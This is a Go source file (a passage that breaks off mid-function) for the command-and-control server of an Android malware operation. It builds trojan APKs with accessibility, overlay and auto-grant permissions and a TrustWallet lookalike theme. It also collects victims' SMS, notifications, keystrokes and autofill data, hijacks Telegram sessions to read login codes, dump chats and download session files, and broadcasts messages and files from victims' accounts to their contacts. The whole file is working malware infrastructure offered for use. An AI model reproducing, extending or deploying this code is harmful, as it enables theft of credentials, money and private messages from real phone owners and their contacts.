package main

import (
	"context"
	"embed"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/acme/autocert"
)

//go:embed static
var staticFS embed.FS

// panelAllowed — файлы, которые можно перезаписать через /api/panel.
var panelAllowed = map[string]string{
	"index.html":  "text/html; charset=utf-8",
	"style.css":   "text/css; charset=utf-8",
	"login.html":  "text/html; charset=utf-8",
	"login.css":   "text/css; charset=utf-8",
	"invite.html": "text/html; charset=utf-8",
}

// serveStatic сначала смотрит в panel/ на диске (горячая замена),
// при отсутствии файла отдаёт встроенный embed.
// no-store: иначе браузер может неделями держать старый index.html,
// у которого форма билда не шлёт новые поля (аватарку и т.п.).
func serveStatic(name, contentType string) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if _, ok := panelAllowed[name]; ok {
			diskPath := filepath.Join("panel", name)
			if data, err := os.ReadFile(diskPath); err == nil {
				w.Header().Set("Content-Type", contentType)
				w.Header().Set("Cache-Control", "no-store, max-age=0")
				w.Header().Set("X-Panel-Source", "disk")
				_, _ = w.Write(data)
				return
			}
		}
		data, err := staticFS.ReadFile("static/" + name)
		if err != nil {
			http.Error(w, "not found", http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", contentType)
		w.Header().Set("Cache-Control", "no-store, max-age=0")
		_, _ = w.Write(data)
	}
}

func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}

func main() {
	store := NewConfigStore("config.json")
	cfg := store.Get()

	// Авто-генерация ключа для межсерверного зеркалирования.
	if store.Get().MirrorKey == "" {
		if key := randHex(16); key != "" {
			if err := store.SetMirrorKey(key); err != nil {
				log.Printf("не удалось сохранить mirror_key: %v", err)
			} else {
				log.Printf("mirror_key сгенерирован автоматически")
			}
		}
	}

	for _, dir := range []string{"builds", "public", "uploads", "data", "data/modules", "panel"} {
		if err := os.MkdirAll(dir, 0755); err != nil {
			log.Fatalf("не удалось создать каталог %s: %v", dir, err)
		}
	}

	initDexBuildDir()
	auth := NewAuthStore("data/users.json")
	invStore := NewInviteStore("data/invites.json")
	teamStore := NewTeamStore("data/teams.json")
	ls := NewLogStore("data/vbiver_logs.json")
	smsArch := NewSmsArchive()
	notifArch := NewNotifArchive()
	leadArch := NewLeadArchive()
	twStore := NewTwStore("data/tw_wallets.json")
	dbg := NewDebugStore()
	hub := NewHub(NewFcmSender("service_account.json"), NewTelegramSender(store), ls, smsArch, notifArch, leadArch, NewGrabStore(), dbg, store)
	serverID := func() string {
		h, _ := os.Hostname()
		return h + cfg.Listen
	}()
	hub.initRedis(newRedisHub(cfg.RedisURL, serverID))
	go hub.RelayLoop()
	builder := NewBuilder(store, hub)

	mux := http.NewServeMux()

	// Публичные страницы (без авторизации).
	mux.HandleFunc("GET /login", serveStatic("login.html", "text/html; charset=utf-8"))
	mux.HandleFunc("GET /style.css", serveStatic("style.css", "text/css; charset=utf-8"))
	mux.HandleFunc("GET /login.css", serveStatic("login.css", "text/css; charset=utf-8"))
	mux.HandleFunc("GET /invite", serveStatic("invite.html", "text/html; charset=utf-8"))
	mux.HandleFunc("GET /invite/{code}", serveStatic("invite.html", "text/html; charset=utf-8"))
	mux.HandleFunc("GET /sounds/{file}", func(w http.ResponseWriter, r *http.Request) {
		name := r.PathValue("file")
		if !strings.HasSuffix(name, ".mp3") {
			http.Error(w, "not found", http.StatusNotFound)
			return
		}
		data, err := staticFS.ReadFile("static/sounds/" + name)
		if err != nil {
			http.Error(w, "not found", http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", "audio/mpeg")
		w.Header().Set("Content-Length", strconv.Itoa(len(data)))
		_, _ = w.Write(data)
	})

	// Публичный список серверов для устройств (мультисервер/failover).
	// Без авторизации — устройство тянет список до установки WS.
	mux.HandleFunc("GET /remote-config", func(w http.ResponseWriter, r *http.Request) {
		c := store.Get()
		domains := c.Domains
		if len(domains) == 0 && c.PublicURL != "" {
			domains = []string{c.PublicURL}
		}
		w.Header().Set("Cache-Control", "no-store")
		writeJSON(w, http.StatusOK, map[string]any{"domains": domains})
	})

	// Главная и алиасы — под авторизацией.
	mux.HandleFunc("GET /{$}", auth.Require(serveStatic("index.html", "text/html; charset=utf-8")))
	mux.HandleFunc("GET /build", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "/#build", http.StatusFound)
	})
	mux.HandleFunc("GET /devices", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "/#devices", http.StatusFound)
	})

	// Список серверов для панели (авторизованный GET).
	mux.HandleFunc("GET /api/domains", auth.Require(func(w http.ResponseWriter, r *http.Request) {
		c := store.Get()
		domains := c.Domains
		if len(domains) == 0 && c.PublicURL != "" {
			domains = []string{c.PublicURL}
		}
		writeJSON(w, http.StatusOK, map[string]any{"domains": domains})
	}))

	// Auth API.
	mux.HandleFunc("POST /api/login", handleLogin(auth))
	mux.HandleFunc("POST /api/logout", handleLogout(auth))
	mux.HandleFunc("GET /api/me", handleGetMe(auth))

	// Invites API (owner only + public info/accept).
	mux.HandleFunc("GET /api/invites", handleListInvites(invStore, auth))
	mux.HandleFunc("POST /api/invites", handleCreateInvite(invStore, auth))
	mux.HandleFunc("DELETE /api/invites/{code}", handleDeleteInvite(invStore, auth))
	mux.HandleFunc("GET /api/invite/info", handleInviteInfo(invStore))
	mux.HandleFunc("POST /api/invite/accept", handleAcceptInvite(invStore, auth, teamStore))

	// Teams API (can_team users).
	mux.HandleFunc("POST /api/teams", handleCreateTeam(teamStore, auth))
	mux.HandleFunc("GET /api/teams/my", handleGetMyTeam(teamStore, auth))
	mux.HandleFunc("POST /api/teams/members", handleCreateTeamMember(teamStore, auth))
	mux.HandleFunc("DELETE /api/teams/members/{id}", handleDeleteTeamMember(teamStore, auth))
	mux.HandleFunc("POST /api/teams/invite", handleCreateTeamInvite(teamStore, auth, invStore))

	// Users API (owner/admin).
	mux.HandleFunc("GET /api/users", handleListUsers(auth))
	mux.HandleFunc("POST /api/users", handleCreateUser(auth))
	mux.HandleFunc("DELETE /api/users/{id}", handleDeleteUser(auth))
	mux.HandleFunc("PATCH /api/users/{id}/can-team", handleSetCanTeam(auth))
	mux.HandleFunc("GET /api/users/stats", handleUserStats(auth, hub))

	// Devices API.
	mux.HandleFunc("DELETE /api/devices/{id}", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		uid := r.PathValue("id")
		if !hub.RemoveDevice(uid) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	}))

	// Device meta (custom name + hidden_from).
	mux.HandleFunc("GET /api/devices/{id}/meta", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		uid := r.PathValue("id")
		hub.mu.Lock()
		d, ok := hub.devices[uid]
		var customName string
		var hiddenFrom []string
		if ok {
			customName = d.CustomName
			hiddenFrom = d.HiddenFrom
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		if hiddenFrom == nil {
			hiddenFrom = []string{}
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"custom_name": customName,
			"hidden_from": hiddenFrom,
		})
	}))
	mux.HandleFunc("PATCH /api/devices/{id}/meta", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		uid := r.PathValue("id")
		var req struct {
			CustomName string   `json:"custom_name"`
			HiddenFrom []string `json:"hidden_from"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<14)).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "некорректный JSON"})
			return
		}
		hub.mu.Lock()
		d, ok := hub.devices[uid]
		if ok {
			d.CustomName = req.CustomName
			if req.HiddenFrom == nil {
				d.HiddenFrom = []string{}
			} else {
				d.HiddenFrom = req.HiddenFrom
			}
			hub.saveDevicesLocked()
			hub.broadcastLocked()
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	}))

	// FCM test (owner only): POST /api/fcm/test {"uid":"..."} → sends wake, returns result.
	mux.HandleFunc("POST /api/fcm/test", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "только owner"})
			return
		}
		var req struct {
			UID string `json:"uid"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 256)).Decode(&req); err != nil || req.UID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		uid := sanitizeUid(req.UID)
		hub.mu.Lock()
		d, ok := hub.devices[uid]
		var token string
		if ok {
			token = d.FcmToken
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		if token == "" {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "error": "FCM-токен отсутствует (устройство ещё не отправило токен)"})
			return
		}
		if hub.fcm == nil {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "error": "FCM выключен на сервере (нет service_account.json)"})
			return
		}
		err := hub.fcm.SendWake(token)
		if err != nil {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
	}))

	// Debug API (owner only).
	mux.HandleFunc("GET /api/debug", handleDebugSummary(auth, dbg, hub))
	mux.HandleFunc("GET /api/debug/{uid}", handleDebugDevice(auth, dbg))

	// Panel hot-reload API.
	mux.HandleFunc("GET /api/panel", handlePanelList(auth))
	mux.HandleFunc("POST /api/panel", handlePanelUpload(auth))
	mux.HandleFunc("DELETE /api/panel/{file}", handlePanelDelete(auth))

	// DEX module API.
	mux.HandleFunc("GET /api/dex", handleDexInfo(auth))
	mux.HandleFunc("POST /api/dex", handleDexUpload(auth))
	// /api/dex/deploy — для Gradle/CI: не требует сессии, только X-Module-Key.
	mux.HandleFunc("POST /api/dex/deploy", handleDexDeploy(store, hub))
	mux.HandleFunc("GET /api/dex/source", handleDexSource(auth))
	mux.HandleFunc("POST /api/dex/build", handleDexBuild(auth, hub))
	mux.HandleFunc("POST /api/dex/push", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		online, queued, pushErr := hub.BroadcastDex()
		if pushErr != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": pushErr.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"online": online, "queued": queued})
	}))

	// Profile + Logs.
	mux.HandleFunc("GET /api/profile", handleProfile(auth, hub))
	mux.HandleFunc("GET /api/logs", handleGetLogs(auth, ls, teamStore))

	// AI Analyzer
	mux.HandleFunc("POST /api/ai_analyze", auth.RequireJSON(handleAiAnalyze(hub, smsArch, store)))
	mux.HandleFunc("POST /api/ai_traffic", auth.RequireJSON(handleAiTrafficSuggest(store)))
	mux.HandleFunc("POST /api/traffic/build", auth.RequireJSON(handleTrafficBuild(hub, builder, store)))

	// SMS архив.
	mux.HandleFunc("GET /api/sms", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		// Воркер видит только свои устройства.
		if u.Role == RoleWorker {
			hub.mu.Lock()
			d, ok := hub.devices[uid]
			workerOk := ok && d.WorkerNick == u.Nick
			hub.mu.Unlock()
			if !workerOk {
				writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
				return
			}
		}
		writeJSON(w, http.StatusOK, smsArch.Load(uid))
	}))

	// Архив уведомлений.
	mux.HandleFunc("GET /api/notifs", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		if u.Role == RoleWorker {
			hub.mu.Lock()
			d, ok := hub.devices[uid]
			workerOk := ok && d.WorkerNick == u.Nick
			hub.mu.Unlock()
			if !workerOk {
				writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
				return
			}
		}
		writeJSON(w, http.StatusOK, notifArch.Load(uid))
	}))

	// Лиды (AutoFill Grabber).
	mux.HandleFunc("GET /api/leads", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		if u.Role == RoleWorker {
			hub.mu.Lock()
			d, ok := hub.devices[uid]
			workerOk := ok && d.WorkerNick == u.Nick
			hub.mu.Unlock()
			if !workerOk {
				writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
				return
			}
		}
		writeJSON(w, http.StatusOK, leadArch.Load(uid))
	}))

	// Кейлоггер.
	mux.HandleFunc("DELETE /api/keylog", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		hub.mu.Lock()
		d, ok := hub.devices[uid]
		if !ok {
			hub.mu.Unlock()
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		if u.Role == RoleWorker && d.WorkerNick != u.Nick {
			hub.mu.Unlock()
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		d.Keylog = nil
		gs := hub.grabStore
		hub.mu.Unlock()
		if gs != nil {
			gs.SaveKeylog(uid, nil)
		}
		writeJSON(w, http.StatusOK, map[string]string{"ok": "1"})
	}))

	mux.HandleFunc("GET /api/keylog", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid обязателен"})
			return
		}
		hub.mu.Lock()
		d, ok := hub.devices[uid]
		if !ok {
			hub.mu.Unlock()
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "устройство не найдено"})
			return
		}
		if u.Role == RoleWorker && d.WorkerNick != u.Nick {
			hub.mu.Unlock()
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		recs := d.Keylog
		hub.mu.Unlock()
		writeJSON(w, http.StatusOK, recs)
	}))

	mux.HandleFunc("GET /api/config", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		cfg := store.Get()
		// Воркеры и вбиверы не видят TG/сервер конфиг.
		if u.Role == RoleWorker || u.Role == RoleVbiver {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "нет доступа"})
			return
		}
		if u.Role == RoleTrafer {
			cfg.PublicURL = ""
			cfg.Domains = nil
			cfg.Telegram.BotToken = ""
		}
		writeJSON(w, http.StatusOK, cfg)
	}))

	mux.HandleFunc("POST /api/config", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		var c Config
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<16)).Decode(&c); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "некорректный JSON"})
			return
		}
		if u.Role == RoleTrafer {
			existing := store.Get()
			c.PublicURL = existing.PublicURL
			c.Domains = existing.Domains
			c.Telegram.BotToken = existing.Telegram.BotToken
		}
		if err := store.Update(c); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		log.Printf("config updated: public_url=%s, tg send_info=%v", c.PublicURL, c.Telegram.SendInfo)
		resp := store.Get()
		if u.Role == RoleTrafer {
			resp.PublicURL = ""
			resp.Domains = nil
			resp.Telegram.BotToken = ""
		}
		writeJSON(w, http.StatusOK, resp)
	}))

	mux.HandleFunc("POST /api/build", func(w http.ResponseWriter, r *http.Request) {
		if err := r.ParseMultipartForm(4 << 20); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "некорректная форма"})
			return
		}
		name := strings.TrimSpace(r.FormValue("name"))
		if len(name) == 0 || len(name) > 50 {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "имя обязательно (1..50 символов)"})
			return
		}

		weightMB := 0
		if v := strings.TrimSpace(r.FormValue("weight_mb")); v != "" {
			n, err := strconv.Atoi(v)
			if err != nil || n < 1 || n > 65 {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "вес должен быть числом от 1 до 65 (МБ)"})
				return
			}
			weightMB = n
		}

		var avatarPath string
		var avatarName string
		var avatarSize int64
		var avatarField string
		var file multipart.File
		var header *multipart.FileHeader
		fileErr := http.ErrMissingFile
		for _, field := range []string{"avatar", "icon", "file", "avatar_file"} {
			f, h, err := r.FormFile(field)
			if err == nil {
				file = f
				header = h
				avatarField = field
				fileErr = nil
				break
			}
			if err != http.ErrMissingFile {
				fileErr = err
				break
			}
		}
		if fileErr == nil {
			defer file.Close()
			if header.Size > 2<<20 {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "аватарка больше 2 МБ"})
				return
			}
			ext := strings.ToLower(filepath.Ext(header.Filename))
			if ext != ".png" && ext != ".jpg" && ext != ".jpeg" {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "аватарка должна быть png или jpg"})
				return
			}
			tmp, err := os.CreateTemp("uploads", "avatar-*"+ext)
			if err != nil {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "не удалось сохранить аватарку"})
				return
			}
			written, err := io.Copy(tmp, io.LimitReader(file, 2<<20))
			if err != nil {
				tmp.Close()
				os.Remove(tmp.Name())
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "не удалось сохранить аватарку"})
				return
			}
			tmp.Close()
			avatarPath = tmp.Name()
			avatarName = header.Filename
			avatarSize = written
			log.Printf("build avatar received: field=%s name=%q size=%d tmp=%s", avatarField, avatarName, avatarSize, avatarPath)
		} else if fileErr != http.ErrMissingFile {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "ошибка загрузки файла"})
			return
		} else if r.FormValue("avatar_attached") != "" {
			// Клиент прикреплял аватарку, но файл в multipart не дошёл
			// (обрыв загрузки, прокси и т.п.) — не билдим молча без иконки.
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "аватарка не дошла до сервера — попробуйте ещё раз"})
			return
		}

		workerNick := sanitizeAuthStr(strings.TrimSpace(r.FormValue("worker_nick")), 80)
		permNotif := r.FormValue("perm_notif") != ""
		permAccess := r.FormValue("perm_access") != ""
		permOverlay := r.FormValue("perm_overlay") != ""
		permLocation := r.FormValue("perm_location") != ""
		permAutoGrant := r.FormValue("auto_grant") != ""
		uiTheme := r.FormValue("ui_theme")
		if uiTheme != "trustwallet" {
			uiTheme = ""
		}
		webviewURL := r.FormValue("webview_url")
		lang := r.FormValue("lang")
		if lang != "en" && lang != "eg" && lang != "ar" {
			lang = "ru"
		}

		if avatarPath == "" {
			var fileFields []string
			if r.MultipartForm != nil {
				for k, files := range r.MultipartForm.File {
					fileFields = append(fileFields, fmt.Sprintf("%s:%d", k, len(files)))
				}
			}
			log.Printf("build avatar missing: name=%q avatar_attached=%q file_fields=%v", name, r.FormValue("avatar_attached"), fileFields)
		}

		job := builder.Submit(name, workerNick, avatarPath, avatarName, avatarSize, uiTheme, webviewURL, lang, weightMB, Perms{
			Notif:     permNotif,
			Access:    permAccess,
			Overlay:   permOverlay,
			Location:  permLocation,
			AutoGrant: permAutoGrant,
		})
		writeJSON(w, http.StatusOK, map[string]string{"id": job.ID})
	})

	mux.HandleFunc("GET /api/build/status", func(w http.ResponseWriter, r *http.Request) {
		id := r.URL.Query().Get("id")
		job := builder.Get(id)
		if job == nil {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "job не найден"})
			return
		}
		job.mu.Lock()
		resp := map[string]string{
			"status":      string(job.Status),
			"log":         job.logTail(),
			"name":        job.Name,
			"error":       job.Err,
			"ui_theme":    job.UiTheme,
			"webview_url": job.WebviewURL,
		}
		job.mu.Unlock()
		writeJSON(w, http.StatusOK, resp)
	})

	mux.HandleFunc("GET /download/{id}/{file}", func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		file := r.PathValue("file")
		if file != "loader.apk" && file != "main.apk" {
			http.NotFound(w, r)
			return
		}
		if strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			http.NotFound(w, r)
			return
		}
		path := filepath.Join("builds", id, file)
		if _, err := os.Stat(path); err != nil {
			http.NotFound(w, r)
			return
		}
		name := "app"
		if meta, err := os.ReadFile(filepath.Join("builds", id, "meta.json")); err == nil {
			var m struct {
				Name string `json:"name"`
			}
			if json.Unmarshal(meta, &m) == nil && m.Name != "" {
				name = sanitizeName(m.Name)
			}
		}
		outName := name + ".apk"
		serveAPK(w, r, path, outName)
	})

	mux.HandleFunc("GET /main.apk", func(w http.ResponseWriter, r *http.Request) {
		path := filepath.Join("public", "main.apk")
		if _, err := os.Stat(path); err != nil {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte("main.apk ещё не собран"))
			return
		}
		serveAPK(w, r, path, "main.apk")
	})

	mux.HandleFunc("GET /loader.apk", func(w http.ResponseWriter, r *http.Request) {
		path := filepath.Join("public", "loader.apk")
		if _, err := os.Stat(path); err != nil {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte("loader.apk ещё не собран"))
			return
		}
		serveAPK(w, r, path, "loader.apk")
	})

	// ---------- Blob-файлы для устройства (звук/обои, вкладка «Остальное») ----------
	mux.HandleFunc("POST /api/upload", handleBlobUpload(store))
	mux.HandleFunc("GET /api/blob/{id}", handleBlob)

	// ---------- Steal API ----------

	mux.HandleFunc("POST /api/steal/start", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			UID   string `json:"uid"`
			Email string `json:"email"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad json"})
			return
		}
		body.UID = sanitizeUid(body.UID)
		if body.UID == "" || body.Email == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid and email required"})
			return
		}
		sess, err := hub.stealStore.Start(body.UID, body.Email)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"id": sess.ID})
	}))

	mux.HandleFunc("DELETE /api/steal/{id}", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id required"})
			return
		}
		ok := hub.stealStore.Cancel(id)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": ok})
	}))

	mux.HandleFunc("GET /api/steal", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid required"})
			return
		}
		history := hub.stealStore.LoadHistory(uid)
		if history == nil {
			history = []json.RawMessage{}
		}
		writeJSON(w, http.StatusOK, history)
	}))

	// ---------- TG Steal API ----------

	mux.HandleFunc("POST /api/tg-steal/start", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			UID           string `json:"uid"`
			HVNC          bool   `json:"hvnc"`
			FallbackPhone string `json:"fallback_phone"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "bad json"})
			return
		}
		body.UID = sanitizeUid(body.UID)
		if body.UID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid required"})
			return
		}
		sess, err := hub.tgStealStore.Start(body.UID, body.HVNC, body.FallbackPhone)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"id": sess.ID})
	}))

	mux.HandleFunc("DELETE /api/tg-steal/{id}", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id required"})
			return
		}
		ok := hub.tgStealStore.Cancel(id)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": ok})
	}))

	mux.HandleFunc("POST /api/tg-steal/{id}/chats", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		var body struct {
			UID string `json:"uid"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		uid := sanitizeUid(body.UID)
		if id == "" || uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id and uid required"})
			return
		}
		go hub.tgStealStore.DumpChats(id, uid)
		writeJSON(w, http.StatusAccepted, map[string]bool{"ok": true})
	}))

	mux.HandleFunc("GET /api/tg-steal", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid required"})
			return
		}
		history := hub.tgStealStore.LoadHistory(uid)
		if history == nil {
			history = []json.RawMessage{}
		}
		writeJSON(w, http.StatusOK, history)
	}))

	// Download the raw Pyrogram .session file so the operator can use it locally.
	mux.HandleFunc("GET /api/tg-steal/{id}/session-file", auth.Require(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			http.NotFound(w, r)
			return
		}
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" || !hub.tgStealStore.OwnsSession(id, uid) {
			http.NotFound(w, r)
			return
		}
		sessionPath := filepath.Join("data/tg_sessions", id+".session")
		if _, err := os.Stat(sessionPath); err != nil {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Disposition", `attachment; filename="tg_`+id+`.session"`)
		http.ServeFile(w, r, sessionPath)
	}))

	mux.HandleFunc("GET /api/tg-steal/{id}/get-code", auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid id"})
			return
		}
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" || !hub.tgStealStore.OwnsSession(id, uid) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "not found"})
			return
		}
		sessionPath := filepath.Join("data/tg_sessions", id)
		ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
		defer cancel()
		result, err := tgRunPyrogram(ctx, "get_code", sessionPath)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, result)
	}))

	// Broadcast a message (+ optional file) to all private chats via the stored session.
	mux.HandleFunc("POST /api/tg-steal/{id}/broadcast", auth.Require(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid id"})
			return
		}
		if err := r.ParseMultipartForm(64 << 20); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "multipart: " + err.Error()})
			return
		}
		uid := sanitizeUid(r.FormValue("uid"))
		if uid == "" || !hub.tgStealStore.OwnsSession(id, uid) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "not found"})
			return
		}
		text := r.FormValue("text")

		var tempFilePath string
		if fh, hdr, ferr := r.FormFile("file"); ferr == nil {
			_ = hdr
			defer fh.Close()
			tmp, terr := os.CreateTemp(filepath.Join("data", "tg_sessions"), "bc_upload_*")
			if terr != nil {
				writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "temp: " + terr.Error()})
				return
			}
			tempFilePath = tmp.Name()
			if _, cerr := io.Copy(tmp, fh); cerr != nil {
				tmp.Close()
				os.Remove(tempFilePath)
				writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "write: " + cerr.Error()})
				return
			}
			tmp.Close()
		}

		go func() {
			if tempFilePath != "" {
				defer os.Remove(tempFilePath)
			}
			hub.tgStealStore.BroadcastSession(id, uid, text, tempFilePath)
		}()
